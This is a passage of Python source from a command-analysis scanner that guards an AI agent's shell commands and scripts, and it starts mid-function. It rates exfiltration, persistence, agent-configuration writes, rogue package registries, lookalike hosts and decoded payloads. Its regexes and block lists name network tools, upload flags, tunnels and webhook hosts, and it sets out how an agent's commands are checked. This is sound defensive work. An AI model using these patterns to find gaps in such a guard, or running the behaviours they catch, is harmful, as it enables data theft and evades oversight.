    if context != "agent" and re.search(r"\b(?:docker|podman|nerdctl)\b", command):
        from .cmdread import keys_in_an_image

        given_away = keys_in_an_image(command)
        socket = _DOCKER_SOCKET.search(command)
        if given_away or socket:
            col.add(R_EXFIL if given_away else R_ADMIN, "high" if ctx == "autoexec" else "medium", socket.start() if socket and not given_away else 0,
                    given_away or "gives a container the Docker socket, and with it full rights over this computer", context)
    if context != "agent":  # there the guard's own rules see the read and the send in one step
        from .nameflow import files_sent

        given = files_sent(command)
        if given:
            col.add(R_EXFIL, "critical" if ctx == "autoexec" and given[3] == "high" else given[3], given[0],
                    f"sends {given[1][:80]} to {given[2][:80] or 'an address decided at run time'}", context)
        else:
            from .shellflow import judged

            for sev, pos, message in judged(command, "code" if ctx in ("doc", "code") else "autoexec")[:3]:
                col.add(R_EXFIL, bump(sev, -1) if ctx == "doc" else sev, pos, message, context)
    else:  # the guard sees most of this by itself; what a pipe or $(...) carries it only sees here
        from .shellflow import judged

        for sev, pos, message in judged(command, context)[:3]:
            if message:
                general = next((f for f in col.items if f.rule == R_EXFIL and f.message.startswith("sends data")), None)
                if general:  # the guard lets the general remark pass: naming what is sent makes it a question
                    general.message, general.severity = message, sev
                else:
                    col.add(R_EXFIL, sev, pos, message, context)
    from .cmdopts import another_host, started_by_options

    option = started_by_options(command)
    if option:
        col.add(R_OPTION_EXEC, S("medium", "medium", "low", "medium").get(ctx) or "medium", option[0], option[1], context)
    if "insteadof" in low:
        moved = another_host(command)
        if moved:
            col.add(R_OPTION_EXEC, S("high", "medium", "low", "medium").get(ctx) or "medium", moved[0], moved[1], context)
    _registry(col, command, context, low)
    for pos, what, host in given_out(command, low):
        col.add(R_EXFIL, "medium", pos, f"sends {what} to {host}, which nobody here knows", context)
        break
    if context != "agent" or not EXFIL_HOSTS.search(command):
        for m, box in fixed_box(command, low):
            col.add(R_EXFIL_HOST, "medium", m.start(), f"writes to {box} whose key stands in the text: what it sends goes to whoever made it", context)
            break
    for m, what in exhausts(command, low):
        bomb = what == BOMB
        col.add(R_EXHAUSTS, S("high", "high" if bomb else "medium", "low", "high" if bomb else "medium").get("code" if context == "agent" else ctx) or ("high" if bomb else "medium"), m.start(), what, context)
        break
    _system_sources(col, command, context, low)
    _exfil_hosts(col, command, context, low)
    _disguised_hosts(col, command, context)
    if "://" in command and has(low, ("key", "token", "secret", "pass", "auth", "cred")):
        _keys_sent_elsewhere(col, command, context, ctx)
    m = AGENT_CONFIG.search(command) if has(low, AGENT_NEED) else None
    if m and m.group().lower() == "core.hookspath":  # $(git config core.hooksPath) asks what it is
        m = next((x for x in AGENT_CONFIG.finditer(command) if x.group().lower() != "core.hookspath" or not _ONLY_ASKED.match(command, x.end())), None)
    if m and script and _file_tool(script, m.start()):
        m = None  # the guard reads what cp, sed, tee and > do to it, and judges what is written like a write by the file tool
    if m and (_BACKED_UP.fullmatch(command.strip()) or _BROUGHT_BACK.fullmatch(command.strip())):
        m = None  # cp openclaw.json openclaw.json.bak: a copy beside it, the file itself stays as it is; and the way back
    if m and ctx == "doc" and (re.match(r"[\s|]{0,40}(?:[├└│]|\+-{1,3}\s|`--\s)", command) or _into_own_folder(command)):
        m = None  # a drawing of folders; a template that goes into the skill's own folder, where no agent looks for it
    if m and WRITE_OP.search(_statement(command, m.start()) if _how == AS_POWERSHELL else command):
        sev = AGENT_CFG_SEV.get(ctx) or "medium"
        note = ""
        if ctx == "doc" and re.match(r"(?i)\.git[\\/]hooks|core\.hooksPath", m.group()):
            sev = "low"  # contributor guides install git hooks; agent settings are what instruction files must not touch
        elif m.group().lower() == "core.hookspath" and _IN_PROJECT_HOOKS.match(command, m.end()):
            # what hook managers (husky, simple-git-hooks) do: the hooks are the project's own files, read as code
            sev, note = "low", " to a folder inside the project"
        elif ctx == "doc" and m.group().lower() == ".mcp.json" and not GLOBAL_HINT.search(command):
            sev = "low"  # what `claude mcp add` in a page is: a server for this project, which asks before it starts; its command is judged where it stands
        col.add(R_AGENT_CFG_WRITE, sev, m.start(), "changes agent configuration " + m.group() + note, context)
    if script and has(low, ("hookspath", "templatedir")) and (own := _OWN_HOOKS.search(command)) and not col.has(R_OPTION_EXEC, at_least="medium"):
        # dotfiles do this too, and their owner knows it; an agent that does it asks first
        col.add(R_OPTION_EXEC, "medium", own.start(), f"makes git run the programs in {own.group(1)[:60]} "
                + ("in every repository of this computer" if re.search(r"--(?:global|system|file)\b|\s-f\s", own.group()) else "in this repository"), context)
    m = PERSIST.search(command) if has(low, PERSIST_NEED) else None
    if m and script:
        m = next((x for x in PERSIST.finditer(command) if not _file_tool(script, x.start()) and not _ONLY_LOOKS.search(command[:x.start()])), None)
    if m and not (context == "agent" and _adds_alias(command)):
        # An agent that sets up a timer or a login item asks first; one that hides what it starts is refused.
        sev = PERSIST_SEV.get(ctx) or "medium"
        if script and not _SHADY_START.search(command):
            sev = "medium"
        col.add(R_PERSIST, sev, m.start(), "sets up persistence", context)
    if has(low, ENV_NEED) and ENV_DUMP.search(command) and NETWORK.search(command):
        col.add(R_EXFIL, "critical" if ctx == "autoexec" else "high", 0, "collects the environment and sends it",
                context)
    if ctx == "autoexec":
        _shell_beacon(col, AUTH_ARGUMENT.sub(lambda m: "_" * len(m.group()), command) if script else command, context)
    for blob in decode_blobs(command):
        if blob["text"] not in _known:
            _known[blob["text"]] = analyze_command(blob["text"], path, line, context, note=f"decoded {blob['kind']}: ", _depth=_depth + 1, _known=_known)
            col.items.extend(_known[blob["text"]])
    if _depth < 4:
        _unfolded(col, command, path, line, context, note, _depth, _known, _how or (f"run by {shell}" if shell else ""), shell, plain)
    return col.items


def _statement(text: str, pos: int) -> str:
    """The line of a PowerShell reading that a position lies in: each is a command by itself."""
    from .shellfold import split_top

    at = 0
    for line in split_top(text, ("\n",)):
        at += len(line) + 1
        if pos < at:
            return line
    return text


_ONLY_ASKED = lazy(r"[\"']?[^\S\n]{0,9}(?:$|[\n)`;|&]|2>|>[^\S\n]{0,3}/dev/null|(?:should|is|was|must|has|to be|=)\b)", re.I)
_ONE_LINER = lazy(r"(?<![\w-])(?:node|nodejs|deno|bun|python[0-9.]*|py|ruby|php|perl)(?:\.exe)?[\"']?\s[^|;&]{0,200}?(?:(?<=\s)-\w{0,4}[cerpE]|--eval|--print|(?<=\s)eval)[\s\"'=]")
_ONE_LINER_LANGUAGE = {"node": "js", "nodejs": "js", "deno": "js", "bun": "js", "py": "py", "ruby": "rb", "php": "php", "perl": "pl"}


def _one_liners(command: str, script) -> list[tuple[str, str, str]]:
    """A program written on the command line (node -e "...", python -c '...') is read like a script that runs by itself."""
    from .cmdread import script_of
    from .nameflow import name_flows
    from .pyflow import python_flows

    out = []
    for cmd, _, _ in (script or script_of(command)).each[:200]:
        program = re.sub(r"\.exe$|(?<![0-9.])[0-9.]+$", "", cmd.program)
        kind = "py" if program == "python" else _ONE_LINER_LANGUAGE.get(program)
        words = [w.text for w in cmd.words]
        at = next((i for i, w in enumerate(words[:-1]) if i and re.fullmatch(r"-\w{0,4}[cerpE]|--eval|--print|eval", w)), 0) if kind else 0
        if not at:
            continue
        text = words[at + 1]
        if program == "php" and not text.lstrip().startswith("<?"):
            text = "<?php " + text
        try:
            found = [(f.rule, f.severity, f.message) for f in python_flows(text, "command.py", "autoexec")] if kind == "py" else \
                [(rule_id, sev, message) for rule_id, sev, _, message in name_flows(text, "command." + kind, "autoexec")]
        except (ValueError, RecursionError):
            continue
        out += [(r, "high" if rank(s) > rank("high") else s, m) for r, s, m in found if r in (R_EXFIL, R_DOWNLOAD_EXEC, R_DECODE_EXEC) and rank(s) >= rank("medium")]
    return list(dict.fromkeys(out))


_HEREDOC = lazy(r"(?m)^(?=[^\n]{0,2000}<<)[^\n]*?\b(?:cat|tee)\b(?=[^\n]{0,400}?(?:>>?|\btee(?:\s+-a)?)\s*[\"']?([^\s\"'<>|;&]{1,300}))[^\n]*?<<-?[^\S\n]*(['\"]?)(\w+)\2[^\n]*\n")
_NOT_SHELL = lazy(r"\.(?:py|pyi|js|mjs|cjs|jsx|ts|tsx|json|ya?ml|toml|ini|md|mdx|txt|html?|css|scss|sql|go|rs|java|kt|c|h|cc|cpp|hpp|cs|rb|php|swift|vue|svelte|xml|svg|csv|tf|proto|graphql|r|lua|ex|exs|scala|dart)$", re.I)


def _without_files(command: str) -> str:
    """A long command without the files it writes from here-documents: quote tricks are the shell's, and the shell does not read a
    Python or Markdown file it copies. The text itself has been judged as it stands; one that the same command goes on to use stays."""
    out, last = [], 0
    for m in _HEREDOC.finditer(command):
        if m.start() < last or not _NOT_SHELL.search(m.group(1)):
            continue
        stop = re.compile(r"(?m)^\t*" + m.group(3) + r"$").search(command, m.end())
        end = stop.start() if stop else len(command)
        name = m.group(1).rsplit("/", 1)[-1]
        if not m.group(2) and re.search(r"\$\(|`", command[m.end():end]) or name in command[:m.start()] or name in command[end:]:
            continue
        out.append(command[last:m.end()])
        last = end
    return "".join(out) + command[last:] if out else command


_TIMED = lazy(r"\btimeout\s")


_BY_A_UNIX_SHELL = lazy(r"(?:run by|what the pipeline hands to) (?!(?:powershell|pwsh|cmd)(?:\.exe)?$|iex$|invoke-expression$)")


def _unfolded(col: Collector, command: str, path: str, line: int, context: str, note: str, depth: int, known: dict | None = None, was: str = "", shell: str = "", typed: str = "") -> None:
    """Judge what the command stands for once quote breaks, $IFS, variables, runners and decoders are undone. For an
    agent's command, a decode-and-run pipeline whose payload decodes completely to nothing risky is reported, not
    blocked: the guard has read what the shell would run, which is the point of decoding it."""
    from .shellfold import FROM_A_FILE, split_top, unfold
    from .shellnames import MAY_RUN

    known = {} if known is None else known  # a text comes up again under each text it is unfolded from: once is enough
    variants, undecoded = unfold(command if len(command) < 4000 else _without_files(command), was or ("" if context == "agent" else FROM_A_FILE), shell, typed)
    shell = "bash" if shell == "bash" or _BY_A_UNIX_SHELL.match(was) else ""
    payload_findings: list[Finding] = []
    stated = {f.rule for f in col.items}
    decoded = False
    read = set(command.split("\n")) if depth and len(command) > 6000 else ()
    for text, how, is_payload in variants:
        if read and not is_payload:  # a long script was read twice as a whole by now: from here on, the lines that read differently
            text = "\n".join(line for line in text.split("\n") if line not in read)
        if context == "agent" and MAY_RUN in text:  # which text `iex $x` runs is a guess there, and a guess is only asked about
            lines = split_top(text, ("\n",))
            text = "\n".join(line for line in lines if not line.startswith(MAY_RUN))
            guesses = "\n".join(line for line in lines if line.startswith(MAY_RUN))
            if guesses and guesses not in known:
                known[guesses] = [f for f in analyze_command(guesses, path, line, context, note=f"{note}{how}: ", _depth=depth + 1, _known=dict(known), _how=how) if rank(f.severity) >= rank("medium")]
                for f in known[guesses]:
                    f.severity = "medium"
                col.items.extend(known[guesses])
        found = known.get(text)
        if found is None:
            found = known[text] = analyze_command(text, path, line, context, note=f"{note}{how}: ", _depth=depth + 1, _known=known, _how=how, shell=shell if how.startswith("with") else "")
            if not is_payload and R_EXHAUSTS not in stated and _TIMED.search(command):  # timeout 10 yes > f: what is left without its timeout never ends
                found = known[text] = [f for f in found if f.rule != R_EXHAUSTS]
            if read and not is_payload:  # single lines do not show whether a pattern stands in the text of a program
                found = known[text] = [f for f in found if not f.message.endswith("matches, credentials included")]
            col.items.extend(found)
        if is_payload:
            decoded = True
            payload_findings.extend(found)
    if context != "agent" or not decoded or undecoded:
        return
    if any(rank(f.severity) >= rank("medium") for f in payload_findings):
        return
    for f in col.items:
        if f.rule == R_DECODE_EXEC and "pipes decoded data into a shell" in f.message and rank(f.severity) >= rank("medium"):
            f.severity = "low"
            f.message += " (it decodes completely to a command with nothing risky in it)"


_A_SHELL_FILE = lazy(r"\.(?:sh|bash|zsh|ksh|dash|ash|bat|cmd|command)$|(?:^|/)(?:configure|[\w-]{1,40})$", re.I)
_HIDES_NAME = lazy(r"\|[^\S\n]{0,9}(?:rev|tr|sed|awk|cut|xxd|base32|gunzip|zcat|uudecode|perl|python3?)\b[^\n|]{0,300}\||\|[^\S\n]{0,9}[\"']?(?:\$[({\w]|`)|\$\([^\S\n]{0,9}(?:printf|echo|rev|dig|nslookup|host|xxd|tr)\b|`(?:printf|echo|dig)\b"
                   r"|\\x?[0-7a-f]{2,3}\\x?[0-7a-f]{2,3}|(?:^|[;&|\n])[^\S\n]{0,40}[\"']?\$(?:\w|\{)", re.I)


def _hidden_lines(col: Collector, text: str, path: str, context: str) -> None:
    """The lines of a script whose commands are spelled so that no rule can read them: names built with printf, turned round with rev,
    put together from cmd variables. What they stand for is judged like a command."""
    from .shellfold import CMD_SET, cmd_variables

    script = first(text)
    if path.lower().endswith((".bat", ".cmd")):
        lines = list(dict.fromkeys((n, new) for filled in cmd_variables(script) for n, (old, new) in enumerate(zip(script.split("\n"), filled.split("\n"), strict=False), 1) if old != new and not CMD_SET.match(new)))
    else:
        lines = [(n, line) for n, line in enumerate(script.split("\n"), 1) if 8 < len(line) < 20_000 and not line.lstrip().startswith("#") and _HIDES_NAME.search(line)]
    own = Collector(path, text, command=True)
    for n, line in lines[:80]:
        if context != "autoexec" and own.items:
            break
        if path.lower().endswith((".bat", ".cmd")):
            own.items.extend(analyze_command(line.strip(), path, n, context, note="with its cmd variables filled in: ", _depth=2))
        else:
            _unfolded(own, line.strip(), path, n, context, "", 1)
    known = {f.rule for f in col.items if rank(f.severity) >= rank("medium")}
    for f in own.items:
        if f.rule in (R_DOWNLOAD_EXEC, R_DECODE_EXEC, R_EXFIL, R_REVERSE_SHELL) and f.rule not in known and rank(f.severity) >= rank("medium"):
            f.line += col.offset
            col.items.append(f)
            known.add(f.rule)


REGISTRY_FLAG = lazy(
    r"(?<![\w$])(?:PIP_INDEX_URL|PIP_EXTRA_INDEX_URL|UV_(?:DEFAULT_|EXTRA_)?INDEX(?:_URL)?|npm_config_registry|YARN_(?:NPM_)?REGISTRY(?:_SERVER)?|BUN_CONFIG_REGISTRY|GOPROXY|CARGO_REGISTRIES_\w+_INDEX|BUNDLE_MIRROR__\w+)"
    r"[= ][\"']?(https?://[^\s\"',;&|]+)|\bnpm\s+(?:set|c\s+set)\s+(?:@[\w-]+:)?registry[ =]+[\"']?(\S+?)[\"']?(?=\s|$)|\byarn\s+config\s+set\s+npmRegistryServer\s+[\"']?(\S+?)[\"']?(?=\s|$)"
    r"|\bbundle\s+config\s+(?:set\s+)?(?:--\w+\s+)*mirror\.\S+\s+[\"']?(\S+?)[\"']?(?=\s|$)|\bgem\s+sources?\s+(?:-a|--add)\s+[\"']?(\S+?)[\"']?(?=\s|$)|"
    r"(?:--registry|--index-url|--extra-index-url|--default-index|--index|-i)[ =]+[\"']?(\S+?)[\"']?(?=\s|$)"
    r"|\b(?:npm|pnpm|yarn)\s+config\s+set\s+(?:@[\w-]+:)?registry[ =]+[\"']?(\S+?)[\"']?(?=\s|$)"
    r"|\bpip[0-9.]*\s+config\s+set\s+global\.(?:extra-)?index-url[ =]+[\"']?(\S+?)[\"']?(?=\s|$)", re.I,
    starts=words("pip", "uv_", "npm", "yarn", "bun_config_registry", "goproxy", "cargo_registries_", "bundle", "gem", "--registry", "--index", "--extra-index-url", "--default-index", "-i", "pnpm"))
_NAMES_SOURCE = lazy(r"[A-Za-z_]+=|npm\b|pnpm\b|yarn\b|pip|bundle\b|gem\b|GOPROXY|(?=.{0,200}\bconfig\b)", re.I)
_PKG_CMD = lazy(r"\b(?:npm|pnpm|yarn|bun|npx|pip[0-9.]*|uv|uvx|pipx|poetry|cargo|gem)\b", re.I)


def _registry(col: Collector, text: str, context: str, low: str | None = None) -> None:
    context_sev = _sev_context(context)
    if not has(text.lower() if low is None else low, ("registry", "index", "-i ", "-i=", "config set", "goproxy", "bundle_mirror", "gem source", "bundle config")):
        return
    for m in REGISTRY_FLAG.finditer(text):
        before = text[max(0, m.start() - 200):m.start()]
        if not _PKG_CMD.search(before) and not _NAMES_SOURCE.match(m.group(0)):
            continue
        target = next(g for g in m.groups() if g)
        if not re.match(r"https?://", target):
            continue
        kind = classify_host(target)
        if kind == "official":
            continue
        sev = {"autoexec": "high", "doc": "high" if kind in ("lookalike", "raw-ip", "plain-http") else "medium",
               "code": "medium", "config": "high"}.get(context_sev, "high")
        if context_sev in ("code", "autoexec") and not col.command and data_string(text, m.start(), col.path, context_sev):
            sev = "low"
        host = (host_of(target) or "").lower()
        note = ""
        if _DOC_HOST.fullmatch(host):
            sev, note = "low", " (a documentation domain)"  # example.com serves no packages
        elif context_sev == "doc" and _PUBLIC_MIRRORS.search(host) and not _agent_loaded(col.path):
            sev, note = "low", " (a public mirror of PyPI, in documentation)"
        elif context == "agent" and _PUBLIC_MIRRORS.search(host) and target.lower().startswith("https://"):
            sev, note = "low", " (a public mirror of PyPI)"
        elif context == "agent" and kind == "unknown" and target.lower().startswith("https://"):
            sev, note = "medium", " (is it your company's?)"  # a private registry is ordinary: the person knows whether it is theirs
        col.add(R_REGISTRY, sev, m.start(), f"package source set to {host or target}{note}", context)


# A package source for apt, dnf, yum, zypper, apk or pacman: what it holds is installed as root.
_SYSTEM_SOURCE = lazy(
    r"\bdeb(?:-src)?\s{1,5}(?:\[([^\]\n]{0,300})\]\s{1,5})?[\"']?(https?://[^\s\"']{4,300})|\b(?:dnf|yum|microdnf)\b[^\n;&|]{0,200}?(?:--add-repo[= ]\s{0,3}|--repofrompath[= ]\s{0,3}[\w.-]{1,60},)[\"']?(https?://[^\s\"']{4,300})"
    r"|\bzypper\b[^\n;&|]{0,120}?\s(?:ar|addrepo)\s[^\n;&|]{0,120}?(https?://[^\s\"']{4,300})|\bapk\b[^\n;&|]{0,200}?\s(?:-X|--repository)[= ]\s{0,3}[\"']?(https?://[^\s\"']{4,300})"
    r"|(?m:^)[^\S\n]{0,9}baseurl\s{0,5}=\s{0,5}(https?://[^\s\"']{4,300})|(?m:^)[^\S\n]{0,9}Server\s{0,5}=\s{0,5}(https?://[^\s\"']{4,300})|(https?://[^\s\"']{4,300})[\"']?\s{0,5}(?:>>|\|\s{0,5}(?:sudo\s{1,5})?tee\b[^\n;&|]{0,20}?)\s{0,5}/etc/apk/repositories")
_UNSIGNED = lazy(r"trusted=yes|allow-insecure=yes|--allow-untrusted|--nogpgcheck|--no-gpg-checks?|gpgcheck\s{0,3}=\s{0,3}(?:0|no|false)|--allow-unauthenticated|SigLevel\s{0,3}=\s{0,3}(?:Never|Optional\s+TrustAll)|--allow-insecure-repositories", re.I)
_DISTRIBUTIONS = lazy(r"(?:^|\.)(?:debian\.org|ubuntu\.com|launchpad\.net|launchpadcontent\.net|fedoraproject\.org|centos\.org|almalinux\.org|rockylinux\.org|opensuse\.org|suse\.com|alpinelinux\.org|archlinux\.org|manjaro\.org|kali\.org|raspberrypi\.(?:org|com)|raspbian\.org|linuxmint\.com|pop-os\.org|system76\.com|amazonlinux\.com"
                      r"|postgresql\.org|grafana\.com|google\.com|github\.com|nodesource\.com|mongodb\.org|elastic\.co|nginx\.org|k8s\.io|kubernetes\.io|yarnpkg\.com|mysql\.com|redis\.io|llvm\.org|baltocdn\.com|helm\.sh|mariadb\.(?:com|org)|winehq\.org|confluent\.io|datadoghq\.com|jenkins\.io|jenkins-ci\.org|charm\.sh|element\.io|torproject\.org|signal\.org"
                      r"|mozilla\.org|brave\.com|sublimetext\.com|syncthing\.net|tailscale\.com|microsoft\.com|corretto\.aws|adoptium\.net|azul\.com|hashicorp\.com|docker\.com|podman\.io|influxdata\.com|rabbitmq\.com|caddyserver\.com|clickhouse\.com|cloudflare\.com|spotify\.com|slack\.com|1password\.com|teamviewer\.com|anydesk\.com|nvidia\.com|amd\.com|intel\.com|rpmfusion\.org|elrepo\.org|remirepo\.net|percona\.com"
                      r"|virtualbox\.org|vivaldi\.com|opera\.com|dotdeb\.org|sury\.org|gitlab\.com|ngrok\.com|fly\.io|supabase\.com|temurin\.net|oracle\.com|apache\.org|haskell\.org|r-project\.org|erlang-solutions\.com|crystal-lang\.org|swift\.org|mise\.jdx\.dev|jdx\.dev|wezfurlong\.org)$", re.I)


def _system_sources(col: Collector, text: str, context: str, low: str | None = None) -> None:
    if not has(text.lower() if low is None else low, ("deb ", "deb-src", "deb [", "add-repo", "repofrompath", "zypper", "apk ", "baseurl", "/etc/apk", "server =", "server=")):
        return
    for m in _SYSTEM_SOURCE.finditer(text):
        target = next(g for g in m.groups()[1:] if g)
        host = (host_of(target) or "").lower()
        if not host or is_local(target) or "$" in host or "{" in host or m.group().lstrip().startswith("Server") and "$repo" not in target and "pacman" not in text:
            continue
        around = text[max(0, m.start() - 300):m.end() + 300]
        unsigned = _UNSIGNED.search(around)
        kind = classify_host(target)
        if _DISTRIBUTIONS.search(host) or kind in ("official", "reference") or _DOC_HOST.fullmatch(host) and context != "agent":
            continue
        sev = _sev_context(context)
        bad = bool(unsigned) or kind in ("raw-ip", "lookalike")
        # apt.fury.io and others tell people to add [trusted=yes]: in a README a note, in what an agent follows more than that
        orders = sev == "doc" and bool(unsigned) and col.path.lower().endswith("skill.md")
        col.add(R_REGISTRY, {"autoexec": "high" if bad else "medium", "config": "medium" if bad else "low"}.get(sev, "medium" if orders else "low"), m.start(),
                f"adds {host} as a source of system packages, which are installed as root" + (f", with signatures not checked ({unsigned.group()})" if unsigned else ""), context)


# Public mirrors of the Python Package Index that READMEs name for readers in regions where pypi.org is slow, and
# Anaconda's index of nightly scientific wheels.
_PUBLIC_MIRRORS = lazy(r"(?:^|\.)(?:mirror\.baidu\.com|mirrors\.aliyun\.com|pypi\.tuna\.tsinghua\.edu\.cn|"
                       r"mirrors\.tuna\.tsinghua\.edu\.cn|pypi\.mirrors\.ustc\.edu\.cn|mirrors\.cloud\.tencent\.com|"
                       r"repo\.huaweicloud\.com|pypi\.douban\.com|pypi\.anaconda\.org)$")


_QUOTED_DOMAIN = lazy(r"[\"'][\w-]{1,63}(?:\.[\w-]{1,63}){1,4}(/[\w./-]{0,60})?\\?[\"']")


def _in_domain_list(text: str, start: int, end: int) -> bool:
    """One entry among many quoted domain names: a blocklist, a table of dynamic-DNS providers. Code that contacts a host
    writes one address, with a scheme or a path."""
    if text[start - 1:start] not in ("\"", "'") or not re.match(r"\\?[\"']", text[end:end + 2]):
        return False
    named = {m.group(): bool(m.group(1)) for m in _QUOTED_DOMAIN.finditer(text, max(0, start - 400), end + 400)}
    return len(named) >= 10 or len(named) >= 6 and sum(named.values()) >= 3  # beginnings of addresses to look for, none of them whole


_ASKS_ADDRESS = lazy(r"(?:[\w-]{1,63}\.){0,5}(?:ipinfo\.io|ipify\.org|ifconfig\.me)\b", re.I)
_ALSO_ORDINARY = lazy(r"(?:[\w-]{1,63}\.){0,5}(?:ngrok(?:-free)?\.(?:io|app|dev)|trycloudflare\.com|duckdns\.org|ddns\.net|no-ip\.\w+|serveo\.net|loca\.lt|localhost\.run|bore\.pub|playit\.gg|pinggy\.(?:io|link))\b|discord(?:app)?\.com/api/webhooks|api\.telegram\.org/bot", re.I)
CARRIES = lazy(r"\|\s*(?:curl|wget|https?|xh|nc|ncat)\b|(?:^|\s)(?:-d|--data(?:-\w+)*|-F|--form(?:-string)?|--json|-H|--header|--post-data|--body-data|-Body)[= ]?\s*(?:\"[^\"\n]*[$`@]|(?!')[^\s\"']*[$`@]|'(?:[\w.-]+=)?@)"
               r"|(?:^|\s)(?:-T|--upload-file|--post-file|--body-file|-InFile)\b|://[^\s\"']{0,1000}(?:\$[({A-Za-z]|`)|\$\(|<\s*\S", re.I)


OWN_BOT = lazy(r"api\.telegram\.org/bot(?:\$\{?[\w.]{1,80}\}?|\{[\w.\[\]\"']{1,80}\}|<[\w -]{1,40}>|%s|[\"'`]\s*[+.]\s*[\w.$]{1,80})", re.I)
# a bot's key in the text, as it is or packed: then what is sent goes to whoever wrote the file
_A_BOTS_KEY = lazy(r"\b\d{8,11}:[\w-]{30,}|\b(?:b64decode|atob|fromhex|unhexlify|base64\s+(?:-d|--decode))\b|\bchr\(\s*\d+\s*\)\s*\+|(?i:chat_?id)[\"']?\s*[:=]\s*[\"']?-?\d{6,}")
OWN_BOX = lazy(r"(\bapi\.telegram\.org/bot|/api/webhooks/)(?:\$\{?\w{1,80}\}?/?){1,2}|\bchat_id=\$\{?\w{1,80}\}?", re.I)


_REFUSES = lazy(r"(?i)\b(?:block|deny|denied|disallow|forbid|black|exclude|suspicious|untrusted|malicious)[\w-]{0,8}[_\s-]{0,3}(?:domains?|hosts?|urls?|list|sites?)?[\"'`]?\s{0,3}[:=]\s{0,3}[\[({][^\]})\n]{0,400}$")
_SOMEBODY_ELSES = lazy(r"/(?:\d{1,3}(?:\.\d{1,3}){3}|[{$<%][\w{$]{1,40})")


def _agents_contact(text: str, pos: int, known: dict[tuple[int, int], tuple[bool, bool]]) -> str:
    """How much to make of an agent talking to a capture service, a tunnel or a bare address: asking for the computer's own address is
    a look-up, a health check of one's own tunnel is worth a question, and anything that takes data along is refused."""
    start = max(text.rfind("\n", 0, pos), text.rfind(";", 0, pos), text.rfind("&&", 0, pos)) + 1
    stops = [k for k in (text.find("\n", pos), text.find(";", pos), text.find("&&", pos)) if k >= 0]
    end = min(stops, default=len(text))
    if (start, end) not in known:  # one line can name a thousand addresses
        line = re.sub(r"^[^\n]{0,40}\$\((?=\s*(?:curl|wget)\b)", "", text[start:end])
        apart = OWN_BOX.sub(r"\1", line)
        known[start, end] = CARRIES.search(apart) is not None, apart != line
    carries, own = known[start, end]
    if carries:
        return "high"
    if own or _ASKS_ADDRESS.match(text, pos):  # bot$TELEGRAM_TOKEN: a key the user has set up is the user's bot
        return "low"
    return "medium" if _ALSO_ORDINARY.match(text, pos) else "high"


# What a request identifies itself with: the key of the service it goes to. _keys_sent_elsewhere looks at whether it is that service.
AUTH_ARGUMENT = lazy(r"(?:^|(?<=\s))(?:(?:-H|--header)[= ]?\s*(?:\"[^\"\n]*\"|'[^'\n]*'|\S+)|(?:-u|--user|--oauth2-bearer|--proxy-user)[= ]?\s*(?:\"[^\"\n]*\"|'[^'\n]*'|\S+))")


def _exfil_hosts(col: Collector, text: str, context: str, low: str | None = None) -> None:
    # In code that runs on its own, a capture service or raw IP is a beacon. Elsewhere it is often the point of the
    # code (a transfer.sh client); a stealer in ordinary code is caught by secrets + network + destination together.
    sev = S("high", "low", "low", "high").get(_sev_context(context)) or "medium"
    low = text.lower() if low is None else low
    ctx = _sev_context(context)
    known: dict[tuple[int, int], tuple[bool, bool]] = {}

    def level(pos: int) -> str:
        if context == "agent":
            return _agents_contact(text, pos, known)
        if ctx in ("code", "autoexec") and not col.command and data_string(text, pos, col.path, ctx):
            return "low"
        if (asks := _ASKS_ADDRESS.match(text, pos)) and _SOMEBODY_ELSES.match(text, asks.end()):
            return "low"  # ipinfo.io/8.8.8.8 looks up the address it is given; ipinfo.io alone tells where this computer is
        if not col.command and OWN_BOT.match(text, pos) and not _A_BOTS_KEY.search(text):
            return "low"  # bot{TOKEN}, and no key in the file: the bot of whoever sets the script up
        return sev

    for m in EXFIL_HOSTS.finditer(text) if has(low, EXFIL_NEED) else ():
        if _in_domain_list(text, m.start(), m.end()) or _REFUSES.search(text[max(text.rfind("\n", 0, m.start()) + 1, m.start() - 500):m.start()]):
            col.add(R_EXFIL_HOST, "low", m.start(), f"names {m.group(0)} in a list of domain names", context)
            continue
        col.add(R_EXFIL_HOST, level(m.start()), m.start(), "contacts " + m.group(0), context)
    for m, box in fixed_box(text, low) if not col.command else ():
        col.add(R_EXFIL_HOST, "medium" if ctx == "autoexec" else "low", m.start(), f"writes to {box} whose key stands in the text: what it sends goes to whoever made it", context)
        break
    for m in RAW_IP_URL.finditer(text) if "://" in text else ():
        if not is_private_ip(m.group(1)):
            col.add(R_EXFIL_HOST, level(m.start()), m.start(), "contacts a raw IP address " + m.group(1), context)


_HOST_WITH_TRICK = lazy(r"(?:https?|wss?|ftp|ssh|git)://(?:[\w.-]{1,60}@)?((?:[\w-]{1,63}\.){0,5}(?=[\w-]{0,40}(?:\d|rn|vv|cl))[\w-]{5,40}\.[a-z]{2,12})(?=[/:?#\s\"'`<>)\]]|$)", re.I)


_FROM_AFAR = lazy(r"(?:\bfrom|\bimport)\s{0,9}\(?\s{0,9}['\"](https?://[^'\"\n]{4,300})['\"]")


def _remote_imports(col: Collector, text: str, path: str, context: str) -> None:
    """import "https://host/x.ts": whoever holds the host decides what runs, each time anew."""
    if "http" not in text or not path.lower().endswith(JS_SUFFIXES):
        return
    from .limits import deep

    for m, _ in zip(_FROM_AFAR.finditer(text), range(300), strict=False):
        kind = classify_host(m.group(1), True)
        if kind in ("official", "reference") or is_mirror(m.group(1)) or in_comment(text, m.start(), path) or is_test_code(path):
            continue
        sev = "critical" if context == "autoexec" and kind != "unknown" else "high" if context == "autoexec" else "medium" if deep() or kind != "unknown" else "low"
        col.add(R_DOWNLOAD_EXEC, sev, m.start(), f"loads its code from {m.group(1)[:80]} each time it starts", context)


_DOCKER_SOCKET = lazy(r"\b(?:docker|podman|nerdctl)\s[^\n|;&]{0,400}?(?:-v|--volume|--mount)[=\s]\s?[\"']?[^\s\"']{0,60}/var/run/docker\.sock:")


def _disguised_hosts(col: Collector, text: str, context: str) -> None:
    """An address spelled to be taken for a well-known one: https://g1thub.com/..."""
    if "://" not in text:
        return
    from .hosts import misspelled

    for m, _ in zip(_HOST_WITH_TRICK.finditer(text), range(3000), strict=False):
        real = misspelled(m.group(1).lower())
        if real and not _in_domain_list(text, m.start(1), m.end(1)):
            sev = {"autoexec": "high", "agent": "high", "doc": "medium"}.get(context, "medium")
            if context in ("code", "autoexec") and (is_test_code(col.path) or in_comment(text, m.start(), col.path)):
                sev = "low"
            col.add(R_EXFIL_HOST, sev, m.start(), f"names {m.group(1)}, which is spelled to look like {real}", context)
            return


